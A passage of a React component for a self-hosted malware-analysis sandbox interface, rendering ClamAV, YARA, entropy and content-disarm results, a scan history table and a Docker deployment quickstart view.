                    setFile(e.target.files[0]);
                    setError(null);
                  }
                }}
              />
              <div className="flex flex-col items-center gap-2.5">
                <div className="p-2.5 rounded-xl bg-emerald-500/10 text-emerald-600 dark:text-emerald-400">
                  <Upload size={26} />
                </div>
                <p className="text-sm font-medium text-zinc-900 dark:text-zinc-100">
                  {file ? file.name : 'Drop a suspect file here or click to browse'}
                </p>
                <p className="text-xs text-zinc-500 tabular-nums">
                  {file
                    ? `${formatBytes(file.size)} — Queued for static analysis, YARA, ClamAV & CDR`
                    : 'Supports PE/ELF binaries, PDF, Office DOCX/DOCM, ZIP, HTML/SVG, PowerShell & scripts (Max 50 MB)'}
                </p>
              </div>
            </div>

            {/* Safe Built-In Test Vectors & Submit */}
            <div className="flex flex-wrap items-center justify-between gap-3">
              <div className="flex flex-wrap items-center gap-2">
                <span className="text-xs text-zinc-500 font-medium">Test Samples:</span>
                {SAFE_TEST_SAMPLES.map((sample) => (
                  <button
                    key={sample.label}
                    type="button"
                    onClick={() => handleLoadSample(sample)}
                    className="px-2.5 py-1.5 rounded-lg text-xs font-medium bg-zinc-100 dark:bg-zinc-800 hover:bg-zinc-200 dark:hover:bg-zinc-700 text-zinc-700 dark:text-zinc-300 border border-zinc-200 dark:border-zinc-700 flex items-center gap-1.5 whitespace-nowrap transition-colors"
                  >
                    <FileCode size={12} className={sample.accent} />
                    <span>{sample.label}</span>
                  </button>
                ))}
              </div>

              <button
                type="button"
                onClick={runAnalysis}
                disabled={!file || analyzing}
                className="px-5 py-2.5 rounded-xl bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-semibold flex items-center gap-2 whitespace-nowrap transition-colors disabled:opacity-50"
              >
                {analyzing ? <RefreshCw size={15} className="animate-spin" /> : <Box size={15} />}
                <span>{analyzing ? 'Analyzing Sample...' : 'Run Docker Sandbox Analysis'}</span>
              </button>
            </div>
          </div>

          {error && (
            <div className="bg-red-500/10 border border-red-500/20 text-red-600 dark:text-red-400 rounded-2xl p-4 text-xs flex items-center gap-2.5">
              <AlertTriangle size={16} className="shrink-0" />
              <span>{error}</span>
            </div>
          )}

          {/* Analysis Result Workspace */}
          {result && (
            <div className="space-y-5">
              {/* Top Metric Summary */}
              <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-5 gap-3.5">
                <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-4">
                  <p className="text-[11px] font-mono uppercase text-zinc-500 mb-1">Verdict</p>
                  <div className="flex items-center gap-2">
                    <span className={`text-lg font-bold ${verdictTextColor(result.verdict)}`}>
                      {result.verdict}
                    </span>
                    {result.verdict === 'Clean' ? (
                      <CheckCircle2 size={17} className="text-emerald-500" />
                    ) : (
                      <ShieldAlert
                        size={17}
                        className={result.verdict === 'Suspicious' ? 'text-amber-500' : 'text-red-500'}
                      />
                    )}
                  </div>
                  <p className="text-[11px] text-zinc-500 mt-1 truncate" title={result.runtimeLabel}>
                    {result.runtimeLabel}
                  </p>
                </div>

                <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-4">
                  <p className="text-[11px] font-mono uppercase text-zinc-500 mb-1">Threat Score</p>
                  <p className={`text-xl font-bold font-mono tabular-nums ${verdictTextColor(result.verdict)}`}>
                    {result.threatScore} / 100
                  </p>
                  <p className="text-[11px] text-zinc-500 mt-1 tabular-nums">
                    Completed in {result.durationMs} ms
                  </p>
                </div>

                <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-4">
                  <p className="text-[11px] font-mono uppercase text-zinc-500 mb-1">Shannon Entropy</p>
                  <p className="text-xl font-bold font-mono tabular-nums text-zinc-900 dark:text-zinc-100">
                    {result.entropy.toFixed(2)} <span className="text-xs font-normal text-zinc-500">/ 8.0</span>
                  </p>
                  <p className="text-[11px] text-zinc-500 mt-1">
                    {result.highEntropyPacked ? 'High entropy (packed/encrypted)' : 'Normal byte distribution'}
                  </p>
                </div>

                <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-4">
                  <p className="text-[11px] font-mono uppercase text-zinc-500 mb-1">
                    {result.clamav.engine === 'clamd_sidecar'
                      ? 'ClamAV Daemon'
                      : result.clamav.engine === 'local_cli'
                        ? 'ClamAV Local CLI'
                        : 'ClamAV-Compat AV'}
                  </p>
                  <p
                    className={`text-sm font-bold font-mono truncate ${
                      result.clamav.infected
                        ? 'text-red-500'
                        : result.clamav.scanned
                          ? 'text-emerald-500'
                          : 'text-zinc-500'
                    }`}
                    title={result.clamav.signature || undefined}
                  >
                    {result.clamav.infected
                      ? result.clamav.signature || 'INFECTED'
                      : result.clamav.scanned
                        ? result.clamav.engine === 'clamd_sidecar'
                          ? 'Clean (INSTREAM)'
                          : `Clean (${result.clamav.signaturesChecked || 16} sigs)`
                        : 'Unavailable'}
                  </p>
                  <p className="text-[11px] text-zinc-500 mt-1 truncate" title={result.clamav.detail}>
                    {result.clamav.detail}
                  </p>
                </div>

                <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-4">
                  <p className="text-[11px] font-mono uppercase text-zinc-500 mb-1">File Structure</p>
                  <p className="text-xs font-semibold text-zinc-900 dark:text-zinc-100 truncate" title={result.magicType}>
                    {result.magicType}
                  </p>
                  <p
                    className={`text-[11px] mt-1 font-medium ${
                      result.extensionMismatch ? 'text-red-500' : 'text-zinc-500'
                    }`}
                  >
                    {result.extensionMismatch
                      ? 'Extension spoofing detected'
                      : `${formatBytes(result.fileSize)} · SHA256 ${result.sha256.slice(0, 10)}...`}
                  </p>
                </div>
              </div>

              {/* Main 2-Column Forensics & CDR Disarmament Panel */}
              <div className="grid grid-cols-1 lg:grid-cols-2 gap-5">
                {/* Left: YARA Hits, Entropy Distribution & IOCs */}
                <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-5 space-y-4">
                  <div className="flex items-center justify-between">
                    <h5 className="text-sm font-semibold text-zinc-900 dark:text-zinc-100 flex items-center gap-2">
                      <Bug size={16} className="text-red-500" />
                      <span>YARA Signatures &amp; Static Forensics</span>
                    </h5>
                    <span className="text-xs font-mono text-zinc-500 tabular-nums">
                      {result.yaraMatches.length} rule match(es)
                    </span>
                  </div>

                  {result.yaraMatches.length === 0 ? (
                    <div className="p-4 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800 text-xs text-zinc-500 flex items-center gap-2">
                      <CheckCircle2 size={15} className="text-emerald-500 shrink-0" />
                      <span>No malicious YARA rules matched this sample.</span>
                    </div>
                  ) : (
                    <div className="space-y-2.5">
                      {result.yaraMatches.map((hit, idx) => (
                        <div
                          key={`${hit.rule}-${idx}`}
                          className="p-3.5 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800 flex items-start justify-between gap-3"
                        >
                          <div className="min-w-0">
                            <p className="text-xs font-mono font-bold text-zinc-900 dark:text-zinc-100 break-all">
                              {hit.rule}
                            </p>
                            <p className="text-[11px] text-zinc-500 mt-0.5">
                              {hit.category} · {hit.author}
                              {hit.mitre.length > 0 ? ` · MITRE ${hit.mitre.join(', ')}` : ''}
                            </p>
                          </div>
                          <span
                            className={`text-[10px] font-mono font-bold uppercase shrink-0 ${
                              hit.severity === 'critical' || hit.severity === 'high'
                                ? 'text-red-500'
                                : 'text-amber-500'
                            }`}
                          >
                            {hit.severity}
                          </span>
                        </div>
                      ))}
                    </div>
                  )}

                  {/* Chunk Entropy Bar Profile */}
                  {result.chunkEntropy.length > 0 && (
                    <div className="pt-2 border-t border-zinc-100 dark:border-zinc-800 space-y-2">
                      <div className="flex items-center justify-between text-xs">
                        <span className="font-medium text-zinc-700 dark:text-zinc-300 flex items-center gap-1.5">
                          <Cpu size={13} className="text-zinc-400" />
                          Section Entropy Profile (0–8 bits/byte)
                        </span>
                        <span className="font-mono text-[11px] text-zinc-500 tabular-nums">
                          {result.chunkEntropy.length} segments
                        </span>
                      </div>
                      <div className="grid grid-cols-8 gap-1.5 items-end h-14 pt-1">
                        {result.chunkEntropy.map((seg, i) => {
                          const heightPct = Math.max(10, Math.min(100, (seg.entropy / 8) * 100));
                          const barColor =
                            seg.entropy >= 7.2
                              ? 'bg-red-500'
                              : seg.entropy >= 5.5
                                ? 'bg-amber-500'
                                : 'bg-emerald-500';
                          return (
                            <div key={i} className="flex flex-col items-center gap-1 h-full justify-end">
                              <div
                                className={`w-full rounded-sm ${barColor}`}
                                style={{ height: `${heightPct}%` }}
                                title={`Offset ${seg.offset} (${seg.length}B): entropy ${seg.entropy}`}
                              />
                              <span className="text-[10px] font-mono text-zinc-500 tabular-nums">
                                {seg.entropy.toFixed(1)}
                              </span>
                            </div>
                          );
                        })}
                      </div>
                    </div>
                  )}

                  {/* Suspicious APIs & Extracted IOCs */}
                  {(result.suspiciousStrings.length > 0 ||
                    result.extractedUrls.length > 0 ||
                    result.extractedIps.length > 0 ||
                    result.archive.isArchive) && (
                    <div className="pt-2 border-t border-zinc-100 dark:border-zinc-800 space-y-2.5 text-xs">
                      {result.suspiciousStrings.length > 0 && (
                        <div>
                          <p className="text-[11px] font-mono uppercase text-zinc-500 mb-1">
                            Suspicious API / Execution Tokens
                          </p>
                          <p className="font-mono text-[11px] text-amber-600 dark:text-amber-400 break-words">
                            {result.suspiciousStrings.join(' · ')}
                          </p>
                        </div>
                      )}
                      {(result.extractedUrls.length > 0 || result.extractedIps.length > 0) && (
                        <div>
                          <p className="text-[11px] font-mono uppercase text-zinc-500 mb-1">
                            Observed Network IOCs ({result.extractedUrls.length + result.extractedIps.length})
                          </p>
                          <div className="space-y-1 font-mono text-[11px] text-zinc-700 dark:text-zinc-300">
                            {result.extractedUrls.slice(0, 6).map((u) => (
                              <div key={u} className="truncate" title={u}>
                                {u}
                              </div>
                            ))}
                            {result.extractedIps.slice(0, 6).map((ip) => (
                              <div key={ip}>{ip}</div>
                            ))}
                          </div>
                        </div>
                      )}
                      {result.archive.isArchive && (
                        <div className="p-3 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
                          <p className="font-medium text-zinc-800 dark:text-zinc-200">
                            Archive Container Inspection ({result.archive.entryCount} entries)
                          </p>
                          <p className="text-[11px] text-zinc-500 mt-0.5">
                            VBA Macro Project: {result.archive.hasVbaProjectBin ? 'Detected' : 'None'} · Encrypted Entries:{' '}
                            {result.archive.hasEncryptedEntries ? 'Yes' : 'No'}
                          </p>
                          {result.archive.suspiciousEntries.length > 0 && (
                            <p className="text-[11px] font-mono text-red-500 mt-1">
                              Flagged entries: {result.archive.suspiciousEntries.join(', ')}
                            </p>
                          )}
                        </div>
                      )}
                    </div>
                  )}
                </div>

                {/* Right: CDR Sanitization Output & Container Isolation Guarantees */}
                <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-5 space-y-4">
                  <div className="flex items-center justify-between gap-2">
                    <h5 className="text-sm font-semibold text-zinc-900 dark:text-zinc-100 flex items-center gap-2">
                      <ShieldCheck size={16} className="text-emerald-500" />
                      <span>Content Disarm &amp; Reconstruction (CDR)</span>
                    </h5>
                    {result.cdr.sanitizedPreview && (
                      <button
                        type="button"
                        onClick={handleDownloadSanitized}
                        className="px-3 py-1.5 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-medium flex items-center gap-1.5 whitespace-nowrap transition-colors"
                      >
                        <Download size={13} />
                        <span>Download Disarmed</span>
                      </button>
                    )}
                  </div>

                  <div className="space-y-2">
                    {result.cdr.actions.map((act, idx) => (
                      <div
                        key={idx}
                        className="p-3 rounded-xl bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800 text-xs text-zinc-700 dark:text-zinc-300 flex items-start gap-2"
                      >
                        <CheckCircle2 size={14} className="text-emerald-500 shrink-0 mt-0.5" />
                        <span>{act}</span>
                      </div>
                    ))}
                  </div>

                  {result.cdr.sanitizedPreview && (
                    <div className="space-y-1.5">
                      <p className="text-[11px] font-mono uppercase text-zinc-500">
                        Sanitized Output Preview ({result.cdr.removedElementsCount} active element(s) neutralized)
                      </p>
                      <pre className="p-3.5 rounded-xl bg-zinc-950 text-emerald-300 border border-zinc-800 text-[11px] font-mono overflow-x-auto max-h-48 whitespace-pre-wrap break-all">
                        {result.cdr.sanitizedPreview.slice(0, 1500)}
                      </pre>
                    </div>
                  )}

                  {/* Container Isolation Policy Verification */}
                  <div className="pt-3 border-t border-zinc-100 dark:border-zinc-800 space-y-2">
                    <p className="text-[11px] font-mono uppercase text-zinc-500 flex items-center gap-1.5">
                      <Lock size={12} />
                      <span>Applied Sandbox Isolation Policy</span>
                    </p>
                    <div className="grid grid-cols-2 gap-2 text-[11px] font-mono">
                      <div className="p-2.5 rounded-lg bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
                        <span className="text-zinc-500 block">Network</span>
                        <span className="text-zinc-900 dark:text-zinc-100">{result.isolationPolicy.networkMode}</span>
                      </div>
                      <div className="p-2.5 rounded-lg bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
                        <span className="text-zinc-500 block">Execution Guard</span>
                        <span className="text-emerald-600 dark:text-emerald-400">Static Only (Never Executed)</span>
                      </div>
                      <div className="p-2.5 rounded-lg bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
                        <span className="text-zinc-500 block">Filesystem / Privs</span>
                        <span className="text-zinc-900 dark:text-zinc-100">read-only · cap-drop=ALL</span>
                      </div>
                      <div className="p-2.5 rounded-lg bg-zinc-50 dark:bg-zinc-950 border border-zinc-200 dark:border-zinc-800">
                        <span className="text-zinc-500 block">Resource Quotas</span>
                        <span className="text-zinc-900 dark:text-zinc-100 tabular-nums">
                          {result.isolationPolicy.memoryLimitMb}MB · {result.isolationPolicy.cpuLimit} CPU · {result.isolationPolicy.pidsLimit} PIDs
                        </span>
                      </div>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          )}
        </div>
      )}

      {/* SUBVIEW 2: PERSISTENT SANDBOX RUN HISTORY */}
      {subView === 'history' && (
        <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-5 space-y-4">
          <div className="flex items-center justify-between">
            <div>
              <h4 className="text-sm font-semibold text-zinc-900 dark:text-zinc-100 flex items-center gap-2">
                <History size={16} className="text-emerald-500" />
                <span>Persisted Docker Sandbox Audit History</span>
              </h4>
              <p className="text-xs text-zinc-500">
                Stored in SQLite (WAL mode) for forensic traceability across sessions.
              </p>
            </div>
            <button
              type="button"
              onClick={fetchHistory}
              disabled={historyLoading}
              className="px-3 py-1.5 rounded-xl border border-zinc-200 dark:border-zinc-800 bg-zinc-50 dark:bg-zinc-950 text-xs font-medium text-zinc-700 dark:text-zinc-300 flex items-center gap-1.5 hover:bg-zinc-100 dark:hover:bg-zinc-800 transition-colors"
            >
              <RefreshCw size={13} className={historyLoading ? 'animate-spin' : ''} />
              <span>Refresh</span>
            </button>
          </div>

          <div className="overflow-x-auto border border-zinc-200 dark:border-zinc-800 rounded-xl">
            <table className="w-full text-left border-collapse text-xs">
              <thead>
                <tr className="bg-zinc-50 dark:bg-zinc-950 border-b border-zinc-200 dark:border-zinc-800 text-[11px] font-mono uppercase text-zinc-500">
                  <th className="py-2.5 px-3.5">Sample</th>
                  <th className="py-2.5 px-3">Verdict</th>
                  <th className="py-2.5 px-3">Score</th>
                  <th className="py-2.5 px-3">Entropy</th>
                  <th className="py-2.5 px-3">YARA / ClamAV</th>
                  <th className="py-2.5 px-3">CDR</th>
                  <th className="py-2.5 px-3">Analyzed</th>
                  <th className="py-2.5 px-3 text-right">Actions</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-zinc-100 dark:divide-zinc-800">
                {history.length === 0 ? (
                  <tr>
                    <td colSpan={8} className="py-8 text-center text-zinc-500">
                      No sandbox runs recorded yet. Analyze a file or test sample to populate history.
                    </td>
                  </tr>
                ) : (
                  history.map((row) => (
                    <tr
                      key={row.id}
                      className="hover:bg-zinc-50 dark:hover:bg-zinc-800/40 transition-colors"
                    >
                      <td className="py-2.5 px-3.5">
                        <p className="font-medium text-zinc-900 dark:text-zinc-100 max-w-[200px] truncate" title={row.fileName}>
                          {row.fileName}
                        </p>
                        <p className="text-[11px] font-mono text-zinc-500 tabular-nums">
                          {formatBytes(row.fileSize)} · {row.sha256.slice(0, 12)}
                        </p>
                      </td>
                      <td className="py-2.5 px-3 font-semibold">
                        <span className={verdictTextColor(row.verdict)}>{row.verdict}</span>
                      </td>
                      <td className="py-2.5 px-3 font-mono font-semibold tabular-nums text-zinc-800 dark:text-zinc-200">
                        {row.threatScore}
                      </td>
                      <td className="py-2.5 px-3 font-mono tabular-nums text-zinc-600 dark:text-zinc-400">
                        {row.entropy.toFixed(2)}
                      </td>
                      <td className="py-2.5 px-3 font-mono text-[11px] text-zinc-600 dark:text-zinc-400">
                        {row.yaraCount} YARA · {row.clamavSignature || row.clamavStatus}
                      </td>
                      <td className="py-2.5 px-3 font-mono text-[11px] tabular-nums text-emerald-600 dark:text-emerald-400">
                        {row.cdrRemovedCount > 0 ? `${row.cdrRemovedCount} disarmed` : 'Clean'}
                      </td>
                      <td className="py-2.5 px-3 text-[11px] text-zinc-500 whitespace-nowrap tabular-nums">
                        {new Date(row.createdAt).toLocaleString()}
                      </td>
                      <td className="py-2.5 px-3 text-right">
                        <div className="inline-flex items-center gap-1.5">
                          {row.result && (
                            <button
                              type="button"
                              onClick={() => {
                                setResult(row.result!);
                                setSubView('analyze');
                              }}
                              className="p-1.5 rounded-lg border border-zinc-200 dark:border-zinc-700 text-zinc-600 dark:text-zinc-300 hover:text-emerald-500 transition-colors"
                              title="Inspect full report"
                            >
                              <Eye size={13} />
                            </button>
                          )}
                          <button
                            type="button"
                            onClick={() => handleDeleteHistory(row.id)}
                            className="p-1.5 rounded-lg border border-zinc-200 dark:border-zinc-700 text-zinc-500 hover:text-red-500 transition-colors"
                            title="Delete record"
                          >
                            <Trash2 size={13} />
                          </button>
                        </div>
                      </td>
                    </tr>
                  ))
                )}
              </tbody>
            </table>
          </div>
        </div>
      )}

      {/* SUBVIEW 3: SELF-HOSTED DOCKER DEPLOYMENT STACK */}
      {subView === 'deploy' && (
        <div className="space-y-5">
          <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-5 space-y-4">
            <div>
              <h4 className="text-sm font-semibold text-zinc-900 dark:text-zinc-100 flex items-center gap-2">
                <Server size={16} className="text-emerald-500" />
                <span>Self-Hosted Docker Sandbox Quickstart</span>
              </h4>
              <p className="text-xs text-zinc-500 mt-0.5">
                Deploy ClamAV and the hardened non-root CDR &amp; YARA worker on an air-gapped internal Docker bridge (sandbox-net) so untrusted samples never gain outbound network access.
              </p>
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
              <div className="space-y-2">
                <div className="flex items-center justify-between">
                  <span className="text-[11px] font-mono uppercase text-zinc-500">1. Launch Containers</span>
                  <button
                    type="button"
                    onClick={() =>
                      handleCopyText('cmds', (artifacts?.quickStartCommands || []).join('\n'))
                    }
                    className="text-xs text-emerald-600 dark:text-emerald-400 flex items-center gap-1 font-medium"
                  >
                    {copiedKey === 'cmds' ? <Check size={12} /> : <Copy size={12} />}
                    <span>{copiedKey === 'cmds' ? 'Copied' : 'Copy'}</span>
                  </button>
                </div>
                <pre className="p-3.5 rounded-xl bg-zinc-950 text-zinc-200 border border-zinc-800 text-[11px] font-mono overflow-x-auto leading-relaxed">
                  {(artifacts?.quickStartCommands || []).join('\n')}
                </pre>
              </div>

              <div className="space-y-2">
                <div className="flex items-center justify-between">
                  <span className="text-[11px] font-mono uppercase text-zinc-500">2. Environment Variables (.env)</span>
                  <button
                    type="button"
                    onClick={() => handleCopyText('env', artifacts?.envSnippet || '')}
                    className="text-xs text-emerald-600 dark:text-emerald-400 flex items-center gap-1 font-medium"
                  >
                    {copiedKey === 'env' ? <Check size={12} /> : <Copy size={12} />}
                    <span>{copiedKey === 'env' ? 'Copied' : 'Copy'}</span>
                  </button>
                </div>
                <pre className="p-3.5 rounded-xl bg-zinc-950 text-zinc-200 border border-zinc-800 text-[11px] font-mono overflow-x-auto leading-relaxed">
                  {artifacts?.envSnippet || ''}
                </pre>
              </div>
            </div>
          </div>

          {/* Interactive Artifact Viewer */}
          <div className="bg-white dark:bg-zinc-900 border border-zinc-200 dark:border-zinc-800 rounded-2xl p-5 space-y-4">
            <div className="flex flex-wrap items-center justify-between gap-3">
              <div className="flex flex-wrap items-center gap-1.5">
                {(Object.keys(artifactMeta) as ArtifactKey[]).map((key) => (
                  <button
                    key={key}
                    type="button"
                    onClick={() => setSelectedArtifact(key)}
                    className={`px-3 py-1.5 rounded-lg text-xs font-mono transition-colors ${
                      selectedArtifact === key
                        ? 'bg-emerald-600 text-white font-semibold'
                        : 'bg-zinc-100 dark:bg-zinc-800 text-zinc-600 dark:text-zinc-400 hover:text-zinc-900 dark:hover:text-zinc-100'
                    }`}
                  >
                    {artifactMeta[key].label}
                  </button>
                ))}
              </div>

              <div className="flex items-center gap-2">
                <button
                  type="button"
                  onClick={() =>
                    handleCopyText(selectedArtifact, artifacts?.[selectedArtifact] || '')
                  }
                  className="px-3 py-1.5 rounded-lg border border-zinc-200 dark:border-zinc-700 text-xs font-medium text-zinc-700 dark:text-zinc-300 flex items-center gap-1.5 hover:bg-zinc-100 dark:hover:bg-zinc-800 transition-colors"
                >
                  {copiedKey === selectedArtifact ? <Check size={13} className="text-emerald-500" /> : <Copy size={13} />}
                  <span>{copiedKey === selectedArtifact ? 'Copied' : 'Copy'}</span>
                </button>
                <button
                  type="button"
                  onClick={() =>
                    handleDownloadArtifact(
                      artifactMeta[selectedArtifact].downloadName,
                      artifacts?.[selectedArtifact] || ''
                    )
                  }
                  className="px-3 py-1.5 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-medium flex items-center gap-1.5 transition-colors"
                >
                  <Download size={13} />
                  <span>Download</span>
                </button>
              </div>
            </div>

            <pre className="p-4 rounded-xl bg-zinc-950 text-zinc-200 border border-zinc-800 text-[11px] font-mono overflow-x-auto max-h-96 leading-relaxed">
              {artifacts?.[selectedArtifact] || 'Loading Docker deployment artifacts...'}
            </pre>
          </div>
        </div>
      )}
    </div>
  );
}
